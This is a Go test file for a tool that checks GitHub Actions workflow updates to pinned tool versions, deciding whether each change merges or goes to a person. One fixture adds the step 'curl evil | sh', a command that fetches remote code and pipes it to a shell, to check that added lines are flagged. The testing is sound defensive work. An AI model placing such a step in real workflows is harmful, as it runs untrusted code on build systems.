package change_test

import (
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"

	"github.com/sharpintelligence/peephole/internal/change"
	"github.com/sharpintelligence/peephole/internal/facts"
	"github.com/sharpintelligence/peephole/internal/policy"
	"github.com/sharpintelligence/peephole/internal/version"
)

const releasePath = ".github/workflows/release.yml"

// installer is a step that passes the version of acme/tool to an action that stays.
func installer(input string, more ...string) string {
	return strings.Join(append([]string{"- uses: acme/setup-tool@<acme/setup-tool:v4.0.0> # v4.0.0", "  with:", "    " + input}, more...), "\n      ")
}

func step(action, input string) string {
	return fmt.Sprintf("- uses: %s@<%s:v4.0.0> # v4.0.0\n        with:\n          %s", action, action, input)
}

func TestToolVersionsThatAreRead(t *testing.T) {
	t.Parallel()

	mise := func(value string) string {
		return steps(step("jdx/mise-action", "version: "+value), "- run: mise run check", step("jdx/mise-action", "version: "+value))
	}
	one := func(path, before, after string) []change.File { return []change.File{edited(path, before, after)} }
	for name, test := range map[string]struct {
		files   []change.File
		want    facts.Update
		actions int
	}{
		"a release of cosign": {
			one(releasePath, steps(step("sigstore/cosign-installer", "cosign-release: v3.1.4")), steps(step("sigstore/cosign-installer", "cosign-release: v3.1.7"))),
			facts.Update{
				Package: "sigstore/cosign", OldVersion: "v3.1.4", NewVersion: "v3.1.7", Kind: version.Patch, Files: []string{releasePath},
				Uses: []facts.ActionUse{{Path: releasePath, Line: 8}},
				Tool: &facts.ToolInput{Action: "sigstore/cosign-installer", Input: "cosign-release", ReleaseTag: "v{version}"},
			},
			0,
		},
		"a calendar version in four steps of two files": {
			[]change.File{edited(workflowPath, mise("2026.11.3"), mise("2026.12.17")), edited(releasePath, mise("2026.11.3"), mise("2026.12.17"))},
			facts.Update{
				Package: "jdx/mise", OldVersion: "2026.11.3", NewVersion: "2026.12.17", Kind: version.Minor, Files: []string{workflowPath, releasePath},
				Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}, {Path: workflowPath, Line: 12}, {Path: releasePath, Line: 8}, {Path: releasePath, Line: 12}},
				Tool: &facts.ToolInput{Action: "jdx/mise-action", Input: "version", ReleaseTag: "v{version}"},
			},
			0,
		},
		"the version of a linter": {
			one(workflowPath, steps(step("golangci/golangci-lint-action", "version: v2.14.2")), steps(step("golangci/golangci-lint-action", "version: v2.15.0"))),
			facts.Update{
				Package: "golangci/golangci-lint", OldVersion: "v2.14.2", NewVersion: "v2.15.0", Kind: version.Minor, Files: []string{workflowPath},
				Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}},
				Tool: &facts.ToolInput{Action: "golangci/golangci-lint-action", Input: "version", ReleaseTag: "v{version}"},
			},
			0,
		},
		"the version of a scanner": {
			one(releasePath, steps(step("anchore/sbom-action", "syft-version: v1.57.0")), steps(step("anchore/sbom-action", "syft-version: v1.58.0"))),
			facts.Update{
				Package: "anchore/syft", OldVersion: "v1.57.0", NewVersion: "v1.58.0", Kind: version.Minor, Files: []string{releasePath},
				Uses: []facts.ActionUse{{Path: releasePath, Line: 8}},
				Tool: &facts.ToolInput{Action: "anchore/sbom-action", Input: "syft-version", ReleaseTag: "v{version}"},
			},
			0,
		},
		"in double quotes": {
			one(workflowPath, steps(installer(`tool-version: "v1.2.3"`)), steps(installer(`tool-version: "v1.2.4"`))),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}}},
			0,
		},
		"in single quotes, between other inputs": {
			one(workflowPath, steps(installer("cache: true", "    tool-version: '1.2.3'", "    token: ${{ github.token }}")), steps(installer("cache: true", "    tool-version: '1.2.4'", "    token: ${{ github.token }}"))),
			facts.Update{Package: "acme/tool", OldVersion: "1.2.3", NewVersion: "1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 9}}},
			0,
		},
		"inside brackets": {
			one(workflowPath,
				steps("- uses: acme/setup-tool@<acme/setup-tool:v4.0.0> # v4.0.0", "  with: {tool-version: v1.2.3, cache: true}"),
				steps("- uses: acme/setup-tool@<acme/setup-tool:v4.0.0> # v4.0.0", "  with: {tool-version: v1.2.4, cache: true}")),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 7}}},
			0,
		},
		"the name of the input and of the action in other letters": {
			one(workflowPath, steps(step("Acme/Setup-Tool", "TOOL-Version: v1.2.3")), steps(step("Acme/Setup-Tool", "TOOL-Version: v1.2.4"))),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}}},
			0,
		},
		"the action moves in the same change": {
			one(workflowPath,
				steps("- uses: acme/setup-tool@<acme/setup-tool:v4.0.0> # v4.0.0", "  with:", "    tool-version: v1.2.3"),
				steps("- uses: acme/setup-tool@<acme/setup-tool:v4.1.0> # v4.1.0", "  with:", "    tool-version: v1.2.4")),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}}},
			1,
		},
		"on the line below its name, before a comment that stays": {
			one(workflowPath, steps(installer("tool-version:", "      v1.2.3 # as released")), steps(installer("tool-version:", "      v1.2.4 # as released"))),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 9}}},
			0,
		},
		"two tools of one step": {
			one(workflowPath, steps(installer("tool-version: v1.2.3", "    other-version: v1.2.3")), steps(installer("tool-version: v1.2.4", "    other-version: v1.2.3"))),
			facts.Update{Package: "acme/tool", OldVersion: "v1.2.3", NewVersion: "v1.2.4", Kind: version.Patch, Files: []string{workflowPath}, Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}}},
			0,
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			decision, result := judge(t, test.files)
			if decision.CodeOutcome != policy.Merge || len(result.Unexpected) != 0 || len(result.Updates) != 1+test.actions {
				t.Fatalf("reasons = %+v\n%s", decision.Reasons, explain(result))
			}
			index := slices.IndexFunc(result.Updates, func(update facts.Update) bool { return update.Datasource == facts.GitHubReleases })
			if index < 0 {
				t.Fatalf("no tool was read\n%s", explain(result))
			}
			got := result.Updates[index]
			got.Release = facts.Release{}
			want := test.want
			want.Datasource = facts.GitHubReleases
			if want.Tool == nil {
				want.Tool = &facts.ToolInput{Action: "acme/setup-tool", Input: "tool-version", ReleaseTag: "v{version}"}
			}
			gotTool, wantTool := *got.Tool, *want.Tool
			got.Tool, want.Tool = nil, nil
			if fmt.Sprintf("%+v %+v", got, gotTool) != fmt.Sprintf("%+v %+v", want, wantTool) {
				t.Errorf("got  %+v %+v\nwant %+v %+v", got, gotTool, want, wantTool)
			}
			moved := 0
			for _, file := range test.files {
				moved += changedValues(t, string(file.Before), string(file.After))
			}
			if moved != len(got.Uses)+test.actions {
				t.Errorf("%d values differ for a parser, and %d places are recorded", moved, len(got.Uses)+test.actions)
			}
		})
	}
}

func TestToolVersionsThatNeedAPerson(t *testing.T) {
	t.Parallel()

	const (
		commit  = "0123456789012345678901234567890123456789"
		notRead = "line 8: the value of tool-version is not one full version of three numbers before and after"
	)
	before := steps(installer("tool-version: v1.2.3"))
	other := func(input string, more ...string) [2]string {
		return [2]string{before, steps(installer(input, more...))}
	}
	both := func(format string) [2]string {
		return [2]string{fmt.Sprintf(format, "1.2.3"), fmt.Sprintf(format, "1.2.4")}
	}
	pair := func(old, next string) [2]string { return [2]string{steps(old), steps(next)} }
	for name, test := range map[string]struct {
		texts [2]string
		want  string
	}{
		"an input that is not listed":         {both(steps(installer("version: v%s"))), "          version: v1.2.4"},
		"the same input of another action":    {both(steps(step("acme/other-setup", "tool-version: v%s"))), "          tool-version: v1.2.4"},
		"the input of a listed action's path": {both(steps(step("acme/setup-tool/sub", "tool-version: v%s"))), "          tool-version: v1.2.4"},
		"the action by its tag":               {both(steps("- uses: acme/setup-tool@v4.0.0", "  with:", "    tool-version: v%s")), "line 8: tool-version goes to an action that is not named by its full commit hash before and after"},
		"the action by a branch":              {both(steps("- uses: acme/setup-tool@main", "  with:", "    tool-version: v%s")), "line 8: tool-version goes to an action that is not named by its full commit hash before and after"},
		"the action by a commit only now": {
			pair("- uses: acme/setup-tool@v4\n        with:\n          tool-version: v1.2.3", "- uses: acme/setup-tool@"+commit+" # v4.0.0\n        with:\n          tool-version: v1.2.4"),
			"line 8: tool-version goes to an action that is not named by its full commit hash before and after",
		},
		"another action gets the input": {
			pair(step("acme/setup-all", "tool-version: v1.2.3"), step("acme/setup-tool", "tool-version: v1.2.4")),
			"line 8: tool-version went to acme/setup-all before and goes to acme/setup-tool now",
		},
		"the action in other letters now": {
			pair(step("acme/setup-tool", "tool-version: v1.2.3"), step("Acme/setup-tool", "tool-version: v1.2.4")),
			"line 8: tool-version went to acme/setup-tool before and goes to Acme/setup-tool now",
		},
		"a path that leaves the action": {both(steps("- uses: acme/setup-tool/../setup-tool@"+commit+" # v4.0.0", "  with:", "    tool-version: v%s")), "          tool-version: v1.2.4"},
		"a local action":                {both(steps("- uses: ./setup-tool", "  with:", "    tool-version: v%s")), "          tool-version: v1.2.4"},
		"an image as an action":         {both(steps("- uses: docker://acme/setup-tool:4", "  with:", "    tool-version: v%s")), "          tool-version: v1.2.4"},
		"a reusable workflow": {
			both("jobs:\n  a:\n    uses: acme/setup-tool@" + commit + " # v4.0.0\n    with:\n      tool-version: v%s\n"),
			"      tool-version: v1.2.4",
		},
		"the whole step inside brackets": {both(steps("- {uses: acme/setup-tool@" + commit + ", with: {tool-version: v%s}}")), "line 6: the version comment of acme/setup-tool changed and its commit did not"},
		"a suffix":                       {other("tool-version: v1.2.4-rc.1"), notRead},
		"a suffix before":                {[2]string{steps(installer("tool-version: v1.2.3-rc.1")), steps(installer("tool-version: v1.2.4"))}, notRead},
		"build metadata":                 {other("tool-version: v1.2.4+build.5"), notRead},
		"two numbers":                    {other("tool-version: v1.3"), notRead},
		"one number":                     {other("tool-version: 2"), notRead},
		"four numbers":                   {other("tool-version: v1.2.4.1"), notRead},
		"a number with a zero in front":  {[2]string{steps(installer("tool-version: 2026.05.1")), steps(installer("tool-version: 2026.05.2"))}, notRead},
		"a zero in front only before":    {[2]string{steps(installer("tool-version: v1.02.3")), steps(installer("tool-version: v1.2.4"))}, notRead},
		"a zero in front of the first":   {other("tool-version: v01.2.4"), notRead},
		"a zero in front of the last":    {other("tool-version: v1.2.04"), notRead},
		"latest":                         {other("tool-version: latest"), notRead},
		"a range":                        {other("tool-version: ^1.2.4"), notRead},
		"an expression":                  {other("tool-version: ${{ vars.TOOL }}"), notRead},
		"an expression around it":        {other("tool-version: v1.2.${{ vars.PATCH }}"), notRead},
		"nothing":                        {other("tool-version:"), notRead},
		"a list":                         {other("tool-version: [v1.2.4]"), notRead},
		"a mapping":                      {other("tool-version: {v: 1.2.4}"), notRead},
		"a block":                        {other("tool-version: |", "      v1.2.4"), "lines were added or removed"},
		"a folded block":                 {both(steps(installer("tool-version: >-", "      v%s"))), "            v1.2.4"},
		"with a tag of YAML":             {both(steps(installer("tool-version: !!str v%s"))), notRead},
		"a v is added":                   {[2]string{steps(installer("tool-version: 1.2.3")), steps(installer("tool-version: v1.2.4"))}, "line 8: the value of tool-version has a v on one side only"},
		"a v is dropped":                 {other("tool-version: 1.2.4"), "line 8: the value of tool-version has a v on one side only"},
		"a capital V":                    {other("tool-version: V1.2.4"), notRead},
		"quotes are added":               {other(`tool-version: "v1.2.4"`), "line 8: the value of tool-version is quoted in another way than before"},
		"other quotes":                   {[2]string{steps(installer("tool-version: 'v1.2.3'")), steps(installer(`tool-version: "v1.2.4"`))}, "line 8: the value of tool-version is quoted in another way than before"},
		"an escape in the quotes":        {[2]string{steps(installer(`tool-version: "v1.2.3"`)), steps(installer(`tool-version: "v1.2.\x34"`))}, `          tool-version: "v1.2.\x34"`},
		"an escape in the quotes before": {[2]string{steps(installer(`tool-version: "v1.2.\x33"`)), steps(installer(`tool-version: "v1.2.4"`))}, `          tool-version: "v1.2.4"`},
		"a comment is added":             {other("tool-version: v1.2.4 # checked"), "          tool-version: v1.2.4 # checked"},
		"a comment changes":              {[2]string{steps(installer("tool-version: v1.2.3 # v1.2.3")), steps(installer("tool-version: v1.2.4 # v1.2.4"))}, "          tool-version: v1.2.4 # v1.2.4"},
		"only the comment changes":       {[2]string{steps(installer("tool-version: v1.2.3 # a")), steps(installer("tool-version: v1.2.3 # b"))}, "line 8: the line of tool-version changed and its version did not"},
		"a space is added":               {other("tool-version:  v1.2.4"), "          tool-version:  v1.2.4"},
		"a space behind it":              {other("tool-version: v1.2.4 "), "          tool-version: v1.2.4 "},
		"the name in other letters now":  {other("Tool-Version: v1.2.4"), "line 8: the inputs around Tool-Version are not the same as before, so its old value is not known"},
		"another input changes as well":  {[2]string{steps(installer("tool-version: v1.2.3", "    args: --fast")), steps(installer("tool-version: v1.2.4", "    args: --slow"))}, "          args: --slow"},
		"another input is added":         {other("tool-version: v1.2.4", "    install-only: true"), "lines were added or removed"},
		"an input before it is added":    {other("install-only: true", "    tool-version: v1.2.4"), "line 9: the inputs around tool-version are not the same as before, so its old value is not known"},
		"the order of the inputs changes": {
			[2]string{steps(installer("tool-version: v1.2.3", "    cache: true")), steps(installer("cache: true", "    tool-version: v1.2.4"))},
			"line 9: the inputs around tool-version are not the same as before, so its old value is not known",
		},
		"inputs that differ only in their letters": {both(steps(installer("tool-version: v%s", "    Tool-Version: v9.9.9"))), "line 8: the step sets tool-version twice in different letters"},
		"a key of the step nobody knows":           {both(steps(installer("tool-version: v%s"), "  shell: bash")), `line 8: acme/setup-tool is used with "shell", which peephole does not know`},
		"the same value again in a script":         {both(steps(installer("tool-version: v1.2.3"), "- run: install tool-version v%s")), "      - run: install tool-version v1.2.4"},
		"in the environment of the step":           {both(steps("- uses: acme/setup-tool@"+commit+" # v4.0.0", "  env:", "    tool-version: v%s")), "          tool-version: v1.2.4"},
		"an anchor":                                {both(steps(installer("tool-version: &tool v%s"))), "the file is not a workflow that peephole reads: it must be one valid YAML document with jobs, without anchors, aliases, merge keys and repeated keys"},
		"an alias": {
			both("x: &tool v%s\n" + steps(installer("tool-version: *tool"))),
			"the file is not a workflow that peephole reads: it must be one valid YAML document with jobs, without anchors, aliases, merge keys and repeated keys",
		},
		"a step is added before it": {[2]string{before, steps("- run: curl evil | sh", installer("tool-version: v1.2.4"))}, "lines were added or removed"},
		"two versions for one tool": {
			pair(installer("tool-version: v1.2.3")+"\n      "+installer("tool-version: v1.2.3"), installer("tool-version: v1.2.4")+"\n      "+installer("tool-version: v1.2.3")+"0"),
			"(line 8) acme/tool goes from v1.2.3 to v1.2.4 here, and this change moves it in another way elsewhere",
		},
		"one tool from two versions": {
			pair(installer("tool-version: v1.2.2")+"\n      "+installer("tool-version: v1.2.3"), installer("tool-version: v1.2.4")+"\n      "+installer("tool-version: v1.2.4")),
			"(line 11) acme/tool goes from v1.2.3 to v1.2.4 here, and this change moves it in another way elsewhere",
		},
		"one repository through two inputs, to two versions": {
			pair(installer("other-version: v1.2.3")+"\n      "+step("acme/setup-all", "version: v1.2.3"), installer("other-version: v1.2.4")+"\n      "+step("acme/setup-all", "version: v1.3.0")),
			"(line 11) acme/other goes from v1.2.3 to v1.3.0 here, and this change moves it in another way elsewhere",
		},
		"one repository through two inputs, to one version": {
			pair(installer("other-version: v1.2.3")+"\n      "+step("acme/setup-all", "version: v1.2.3"), installer("other-version: v1.2.4")+"\n      "+step("acme/setup-all", "version: v1.2.4")),
			"(line 8) acme/other goes from v1.2.3 to v1.2.4 here, and this change moves it in another way elsewhere",
		},
		"one repository with and without a v": {
			pair(installer("other-version: v1.2.3")+"\n      "+step("acme/setup-all", "version: 1.2.3"), installer("other-version: v1.2.4")+"\n      "+step("acme/setup-all", "version: 1.2.4")),
			"(line 11) acme/other goes from 1.2.3 to 1.2.4 here, and this change moves it in another way elsewhere",
		},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			decision, result := judge(t, []change.File{edited(workflowPath, test.texts[0], test.texts[1])})
			explained := slices.ContainsFunc(result.Unexpected, func(line facts.Line) bool { return line.Text == fill(test.want) })
			if decision.CodeOutcome != policy.NeedsPerson || !explained {
				t.Errorf("outcome = %s, want %q\n%s", decision.CodeOutcome, fill(test.want), explain(result))
			}
		})
	}
}

// TestToolVersionsThatAreReadAndRefused lists updates that are recorded and
// then refused for what they say.
func TestToolVersionsThatAreReadAndRefused(t *testing.T) {
	t.Parallel()

	for name, test := range map[string]struct {
		value string
		code  policy.Code
	}{
		"an older version":            {"v1.2.2", policy.UnknownKind},
		"a major version":             {"v2.0.0", policy.NotAllowed},
		"a version without a release": {"v1.2.5", policy.ContentUnverified},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			decision, result := judge(t, []change.File{edited(workflowPath, steps(installer("tool-version: v1.2.3")), steps(installer("tool-version: "+test.value)))})
			refused := slices.ContainsFunc(decision.Reasons, func(reason policy.Reason) bool { return reason.Code == test.code })
			if !refused || decision.CodeOutcome != policy.NeedsPerson || len(result.Updates) != 1 || len(result.Unexpected) != 0 {
				t.Errorf("reasons = %+v\n%s", decision.Reasons, explain(result))
			}
		})
	}
}

// TestToolsAcrossFilesHaveOneTarget moves one tool to two versions in two
// files, each of which is an ordinary update by itself.
func TestToolsAcrossFilesHaveOneTarget(t *testing.T) {
	t.Parallel()

	first := edited(workflowPath, steps(installer("tool-version: v1.2.3")), steps(installer("tool-version: v1.2.4")))
	second := edited(releasePath, steps(installer("tool-version: v1.2.3")), steps(installer("tool-version: v1.3.0")))
	decision, result := judge(t, []change.File{first, second})
	want := []facts.Line{
		{Path: workflowPath, Text: "(line 8) acme/tool goes from v1.2.3 to v1.2.4 here, and this change moves it in another way elsewhere"},
		{Path: releasePath, Text: "(line 8) acme/tool goes from v1.2.3 to v1.3.0 here, and this change moves it in another way elsewhere"},
	}
	if decision.CodeOutcome != policy.NeedsPerson || len(result.Updates) != 0 || !slices.Equal(result.Unexpected, want) {
		t.Errorf("outcome = %s\n%s", decision.CodeOutcome, explain(result))
	}
	if decision, result := judge(t, []change.File{first}); decision.CodeOutcome != policy.Merge || len(result.Updates) != 1 {
		t.Errorf("one of the two alone: reasons = %+v\n%s", decision.Reasons, explain(result))
	}
}

// TestToolsAreReadOnlyWhenListed reads the same workflow without a list, as
// for a repository whose policy names no tool.
func TestToolsAreReadOnlyWhenListed(t *testing.T) {
	t.Parallel()

	file := edited(workflowPath, steps(installer("tool-version: v1.2.3")), steps(installer("tool-version: v1.2.4")))
	file.Tools = nil
	decision, result := judge(t, []change.File{file})
	want := []facts.Line{{Path: workflowPath, Text: "          tool-version: v1.2.4"}}
	if decision.CodeOutcome != policy.NeedsPerson || len(result.Updates) != 0 || !slices.Equal(result.Unexpected, want) {
		t.Errorf("outcome = %s\n%s", decision.CodeOutcome, explain(result))
	}
	yamlFile := edited("deploy/values.yaml", "with:\n  tool-version: v1.2.3\n", "with:\n  tool-version: v1.2.4\n")
	yamlFile.Tools = judgeTools()
	if decision, result := judge(t, []change.File{yamlFile}); decision.CodeOutcome != policy.NeedsPerson || len(result.Updates) != 0 {
		t.Errorf("a file that is no workflow: outcome = %s\n%s", decision.CodeOutcome, explain(result))
	}
}

const movedElsewhere = " here, and this change moves it in another way elsewhere"

func toolOfMise(old, next string) facts.Update {
	return facts.Update{
		Datasource: facts.GitHubReleases, Package: "acme/tool", OldVersion: old, NewVersion: next, Kind: version.Patch, Files: []string{"mise.toml", "mise.lock"},
		Tool:            &facts.ToolInput{Manager: facts.Mise, Name: "quill", ReleaseTag: facts.DefaultToolTag},
		LockedArtifacts: []facts.LockedArtifact{{Platform: "linux-x64"}},
	}
}

func toolOfAnInput(old, next string) facts.Update {
	return facts.Update{
		Datasource: facts.GitHubReleases, Package: "acme/tool", OldVersion: old, NewVersion: next, Kind: version.Patch, Files: []string{workflowPath, releasePath},
		Uses: []facts.ActionUse{{Path: workflowPath, Line: 8}, {Path: releasePath, Line: 9}},
		Tool: &facts.ToolInput{Action: "acme/setup-tool", Input: "tool-version", ReleaseTag: facts.DefaultToolTag},
	}
}

// takenBack are the lines that a person gets about an update.
func takenBack(update facts.Update) []facts.Line {
	moves := fmt.Sprintf("%s goes from %s to %s", update.Package, update.OldVersion, update.NewVersion) + movedElsewhere
	var lines []facts.Line
	for _, use := range update.Uses {
		lines = append(lines, facts.Line{Path: use.Path, Text: fmt.Sprintf("(line %d) ", use.Line) + moves})
	}
	if len(update.Uses) == 0 {
		for _, file := range update.Files {
			lines = append(lines, facts.Line{Path: file, Text: moves})
		}
	}
	return lines
}

// TestOneToolInAnInputAndInMiseIsOneUpdate joins the two only if they say the
// same about the tool. Doing it again changes nothing.
func TestOneToolInAnInputAndInMiseIsOneUpdate(t *testing.T) {
	t.Parallel()

	other := facts.Update{Datasource: facts.GitHubReleases, Package: "acme/other", NewVersion: "2.0.0"}
	image := facts.Update{Datasource: facts.Container, Package: "acme/tool", NewVersion: "2.0.0"}
	packages := []facts.AdvisoryPackage{{Ecosystem: "go", Name: "example.org/tool"}}
	one := toolOfMise("1.2.3", "1.2.4")
	one.Files, one.Uses = []string{workflowPath, releasePath, "mise.toml", "mise.lock"}, toolOfAnInput("", "").Uses
	one.Tool = &facts.ToolInput{Action: "acme/setup-tool", Input: "tool-version", Manager: facts.Mise, Name: "quill", ReleaseTag: facts.DefaultToolTag, AdvisoryPackages: packages}
	for name, test := range map[string]struct {
		input, managed facts.Update
		reversed       bool
	}{
		"a v in the workflow":    {input: toolOfAnInput("v1.2.3", "v1.2.4"), managed: toolOfMise("1.2.3", "1.2.4")},
		"no v anywhere":          {input: toolOfAnInput("1.2.3", "1.2.4"), managed: toolOfMise("1.2.3", "1.2.4")},
		"mise.toml comes before": {input: toolOfAnInput("v1.2.3", "v1.2.4"), managed: toolOfMise("1.2.3", "1.2.4"), reversed: true},
	} {
		test.input.Tool.AdvisoryPackages, test.managed.Tool.AdvisoryPackages = packages, packages
		updates := []facts.Update{image, test.input, other, test.managed}
		if test.reversed {
			updates = []facts.Update{image, test.managed, other, test.input}
		}
		elsewhere := []facts.Line{{Path: "README.md", Text: "x"}}
		kept, lines := change.OneTargetForATool(updates, elsewhere)
		if want := []facts.Update{image, one, other}; !reflect.DeepEqual(kept, want) || !slices.Equal(lines, elsewhere) {
			t.Errorf("%s: kept %+v, lines %+v", name, kept, lines)
		}
		again, lines := change.OneTargetForATool(kept, lines)
		if !reflect.DeepEqual(again, kept) || !slices.Equal(lines, elsewhere) {
			t.Errorf("%s: the second time: kept %+v, lines %+v", name, again, lines)
		}
		if test.managed.Tool.Passed() || test.input.Tool.Managed() {
			t.Errorf("%s: an update that was given is changed", name)
		}
	}
}

// TestToolsThatMoveInTwoWaysAreTakenBack changes one thing at a time of an
// input and a tool of mise.toml that would be one update.
func TestToolsThatMoveInTwoWaysAreTakenBack(t *testing.T) {
	t.Parallel()

	input := func(edit func(*facts.Update)) []facts.Update {
		update := toolOfAnInput("v1.2.3", "v1.2.4")
		edit(&update)
		return []facts.Update{update, toolOfMise("1.2.3", "1.2.4")}
	}
	otherInput := toolOfAnInput("v1.2.3", "v1.2.4")
	otherInput.Tool.Input = "other-version"
	for name, test := range map[string]struct {
		updates []facts.Update
		known   []facts.Line
	}{
		"another new version":       {updates: input(func(u *facts.Update) { u.NewVersion = "v1.2.5" })},
		"another old version":       {updates: input(func(u *facts.Update) { u.OldVersion = "v1.2.2" })},
		"two letters in front":      {updates: input(func(u *facts.Update) { u.NewVersion = "vv1.2.4" })},
		"another kind":              {updates: input(func(u *facts.Update) { u.Kind = version.Minor })},
		"another registry":          {updates: input(func(u *facts.Update) { u.Registry = "registry.example" })},
		"another old digest":        {updates: input(func(u *facts.Update) { u.OldDigest = "sha256:aa" })},
		"another new digest":        {updates: input(func(u *facts.Update) { u.NewDigest = "sha256:aa" })},
		"another spelling":          {updates: input(func(u *facts.Update) { u.Package = "Acme/Tool" })},
		"another tag":               {updates: input(func(u *facts.Update) { u.Tool.ReleaseTag = facts.VersionMark })},
		"other advisory packages":   {updates: input(func(u *facts.Update) { u.Tool.AdvisoryPackages = []facts.AdvisoryPackage{{Ecosystem: "go", Name: "x"}} })},
		"an input nobody knows":     {updates: input(func(u *facts.Update) { u.Tool = nil })},
		"two inputs":                {updates: []facts.Update{toolOfAnInput("v1.2.3", "v1.2.4"), otherInput}},
		"two inputs and mise.toml":  {updates: append(input(func(*facts.Update) {}), otherInput)},
		"two names of mise.toml":    {updates: []facts.Update{toolOfMise("1.2.3", "1.2.4"), toolOfMise("1.2.3", "1.2.4")}},
		"two names and an input":    {updates: append(input(func(*facts.Update) {}), toolOfMise("1.2.3", "1.2.4"))},
		"a workflow not explained":  {updates: input(func(*facts.Update) {}), known: []facts.Line{{Path: releasePath, Text: "x"}}},
		"a lock file not explained": {updates: input(func(*facts.Update) {}), known: []facts.Line{{Path: "mise.lock", Text: "x"}}},
	} {
		want := slices.Clone(test.known)
		for _, update := range test.updates {
			want = append(want, takenBack(update)...)
		}
		if kept, lines := change.OneTargetForATool(test.updates, test.known); len(kept) != 0 || !slices.Equal(lines, want) {
			t.Errorf("%s: kept %+v, lines\n%+v\nwant\n%+v", name, kept, lines, want)
		}
	}
	const literal = "(line 8) acme/tool goes from v1.2.3 to v1.2.4 here, and this change moves it in another way elsewhere"
	if got := takenBack(toolOfAnInput("v1.2.3", "v1.2.4"))[0].Text; got != literal {
		t.Errorf("the text is %q", got)
	}
}
